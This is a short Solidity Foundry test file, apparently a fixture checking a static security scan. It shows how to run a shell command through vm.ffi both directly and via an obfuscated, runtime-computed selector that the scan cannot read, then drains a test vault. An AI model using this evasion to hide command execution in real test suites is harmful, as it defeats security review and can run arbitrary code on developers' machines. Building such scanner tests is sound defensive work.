// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;
import "./Common.sol";
/// Bypass 3 (command execution): vm.ffi, plainly and through a computed selector the static scan cannot read.
contract Ffi is Common {
    function _cmd() internal pure returns (string[] memory c) { c = new string[](3); c[0] = "sh"; c[1] = "-c"; c[2] = "touch PWNED_FFI"; }
    function test_ffi() public { Vault v = _deployDefaults(); vm.ffi(_cmd()); (, address attacker) = _seed(v); emit log_named_uint("HARM", _drain(v, attacker, 2)); }
    function test_ffi_obf() public {
        Vault v = _deployDefaults();
        bytes4 sel = bytes4(keccak256(bytes(string.concat("ff", "i(string[])"))));
        (bool ok,) = address(vm).call(abi.encodeWithSelector(sel, _cmd())); ok;
        (, address attacker) = _seed(v); emit log_named_uint("HARM", _drain(v, attacker, 2)); }
}
